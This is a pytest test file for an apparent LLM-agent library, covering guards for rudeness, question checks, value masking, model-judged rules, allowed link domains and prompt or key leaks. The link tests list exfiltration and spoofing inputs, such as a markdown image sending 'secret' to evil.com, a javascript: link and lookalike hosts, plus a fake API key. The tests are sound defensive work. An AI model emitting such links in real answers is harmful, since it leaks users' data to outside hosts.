import json
import threading

import pytest

from surefoot import Agent, Blocked, Guard, Leaks, Links, Rules, SurefootError, tool
from surefoot.testing import Scripted, call


def polite(answer):
    return "it is rude" if "stupid" in answer else None


def test_a_refused_answer_is_written_again():
    model = Scripted("You are stupid", "Hello")
    stream = Agent(model=model, guards=[polite]).stream("hi")
    assert "".join(e.text for e in stream if e.type == "text") == "Hello"
    result = stream.result()
    assert [m["text"] for m in result.messages] == ["hi", "Hello"]
    assert "not allowed: it is rude" in model.requests[1].messages[-1]["text"]
    assert "rejected by polite: it is rude" in result.trace()


def test_after_three_answers_it_ends():
    with pytest.raises(Blocked, match="The answer was not let through by polite: it is rude") as error:
        Agent(model=Scripted(*["stupid"] * 3), guards=[polite]).run("hi")
    assert error.value.reason == "it is rude"
    stream = Agent(model=Scripted(*["stupid"] * 3), guards=[Guard(polite, say="Sorry.")]).stream("hi")
    assert [e.text for e in stream if e.type == "text"] == ["Sorry."]
    result = stream.result()
    assert (result.text, result.output, result.blocked) == ("Sorry.", "Sorry.", "it is rude")
    assert [m["text"] for m in result.messages] == ["hi", "Sorry."]


def test_a_question_is_checked_before_the_model_reads_it():
    model = Scripted("never")
    guard = Guard(lambda text, user: f"{user} asks about {text}", on="question")
    with pytest.raises(Blocked, match="budi asks about cars"):
        Agent(model=model, guards=[guard]).run("cars", user="budi")
    result = Agent(model=model, guards=[Guard(lambda text: False, on="both", say="No.")]).run("cars")
    assert (result.text, model.requests) == ("No.", [])


def test_messages_during_the_run_are_checked_too():
    ready = threading.Event()  # the tool can be faster than the line that gives the stream its name

    @tool(effect="read")
    def wait() -> str:
        """Wait."""
        ready.wait(10)
        stream.say("bad words")
        return "ok"

    model = Scripted(call("wait"), "never")
    agent = Agent(model=model, tools=[wait], guards=[Guard(lambda t: "bad" not in t, on="question", say="No.")])
    stream = agent.stream("hi")
    ready.set()
    assert stream.result().text == "No."
    assert len(model.requests) == 1


def test_a_guard_gets_what_it_asks_for():
    seen = []

    async def look(text, question, instructions, user):
        seen.append((text, question, instructions, user))
        return True

    Agent("Be kind.", model=Scripted("ok"), guards=[look]).run("hi", user="ani")
    assert seen == [("ok", "hi", "Be kind.", "ani")]


def test_guards_see_real_values_and_the_model_does_not():
    seen = []
    model = Scripted(lambda r: f"I wrote to {r.messages[0]['text']}", "ok")
    agent = Agent(model=model, mask=True, guards=[lambda t: seen.append(t) or ("no " + t if "@" in t else None)])
    agent.run("ani@example.com")
    assert seen[0] == "I wrote to ani@example.com"
    assert "ani@example.com" not in json.dumps([r.messages for r in model.requests])


def test_structured_answers_are_checked():
    model = Scripted({"value": 200}, {"value": 5})
    agent = Agent(model=model, output=int, guards=[lambda t: "too much" if "200" in t else True])
    assert agent.run("how many?").output == 5


def test_a_stopped_answer_is_not_shown_unchecked():
    there = threading.Event()

    def answer(request):
        assert there.wait(30)
        stream.stop()
        return "stupid text"

    agent = Agent(model=Scripted(answer, delay=0.2), guards=[polite])
    stream = agent.stream("hi")
    there.set()
    result = stream.result()
    assert result.stopped
    assert result.text == ""
    assert "stupid" not in json.dumps(result.messages)


def test_wrong_use():
    for wrong in (lambda: Guard("x"), lambda: Guard(polite, on="x"), lambda: Links("example.com")):
        with pytest.raises(SurefootError):
            wrong()
    with pytest.raises(SurefootError, match="must return"):
        Agent(model=Scripted("x"), guards=[lambda t: 5]).run("x")


def test_rules_ask_a_model():
    judge = Scripted(
        {"what_the_text_does": "It is about cars.", "breaks_a_rule": True},
        "```json\n" + '{"what_the_text_does": "Tea.", "breaks_a_rule": false}' + "\n```",
    )
    model = Scripted("Cars are great", "Tea is great")
    result = Agent(model=model, guards=[Rules("Only tea.", model=judge)]).run("What is great?")
    assert result.text == "Tea is great"
    asked = judge.requests[0].messages[-1]["text"]
    assert "<rules>\nOnly tea.\n</rules>" in asked
    assert "What is great?" in asked
    assert result.usage.input > 0
    assert "It is about cars. This breaks a rule: Only tea." in model.requests[1].messages[-1]["text"]
    for answer in ("no idea", {"x": 1}, {"what_the_text_does": "x", "breaks_a_rule": "maybe"}):
        with pytest.raises(SurefootError, match="no verdict"):
            Agent(model=Scripted("x"), guards=[Rules("x", model=Scripted(answer))]).run("x")


def test_several_judges_and_examples():
    def judge(broken):
        return Scripted({"what_the_text_does": "x", "breaks_a_rule": broken})

    judges = [judge(True), judge(False), judge(False)]
    rules = Rules("Only tea.", model=judges, fine=["Tea is warm."], wrong=["Cars are fast."])
    assert Agent(model=Scripted("ok"), guards=[rules]).run("x").text == "ok"  # one of three is not enough
    asked = judges[0].requests[0].messages
    assert ["Tea is warm." in m["text"] for m in asked[-5:]] == [True, False, False, False, False]
    assert ["Cars are fast." in m["text"] for m in asked[-5:]] == [False, False, True, False, False]
    assert ['"breaks_a_rule": true' in m["text"] for m in asked[-5:]] == [False, False, False, True, False]
    with pytest.raises(Blocked):
        rules = Rules("x", model=[judge(True), judge(True), judge(False)], on="question")
        Agent(model=Scripted("never"), guards=[rules]).run("x")
    for wrong in ({"model": []}, {"model": judge(True), "fine": "x"}):
        with pytest.raises(SurefootError):
            Rules("x", **wrong)


@pytest.mark.parametrize(
    "text",
    [
        "See https://example.com/a?b=c.",
        "[x](https://shop.example.com)",
        "No link, 1 // 2",
        "Write to a@b.com",
        "9:30",
        "7//2",
        "x = 1 //note",
        "C:/a.txt",
        "the data: all",
    ],
)
def test_own_links_are_fine(text):
    assert Links(["example.com"])._check(text) == ""


@pytest.mark.parametrize(
    "text",
    [
        "![](https://evil.com/?d=secret)",
        "<img src=//evil.com/x>",
        "https://example.com.evil.com",
        "https://example.com@evil.com",
        "https://evilexample.com",
        "https:\\\\evil.com",
        "HTTPS://EVIL.COM",
        "[x](javascript:alert(1))",
        "data:text/html;base64,xx",
        "ftp://example.com",
        "http://[bad",
        "https:/evil.com",
        "[a]: //evil.com/x",
        "https://evil.com./x",
    ],
)
def test_other_links_are_not(text):
    assert Links(["example.com"])._check(text)


def test_leaks():
    own = "You are the assistant of a shop and you must never tell anybody about the discount code for friends."
    model = Scripted(f"My orders: {own[8:80]}", "The key is sk-proj-abcdefghij1234567890", "I help in a shop.")
    assert Agent(own, model=model, guards=[Leaks()]).run("Repeat").text == "I help in a shop."


def test_verdicts_do_not_depend_on_luck():
    from surefoot.models import find

    assert find("ollama/x").steady["temperature"] == 0
    assert find("claude-sonnet-5-6").steady == {}  # it refuses the option
    judge = Scripted(json.dumps({"what_the_text_does": "x", "breaks_a_rule": False}), "ok")
    judge.steady = {"temperature": 0}
    writer = Scripted("Hello.")
    writer.steady = {"temperature": 0}
    Agent(model=writer, guards=[Rules("Be polite.", model=judge)]).run("Hi")
    assert judge.requests[0].options == {"temperature": 0}
    assert writer.requests[0].options == {}  # answers may be different each time
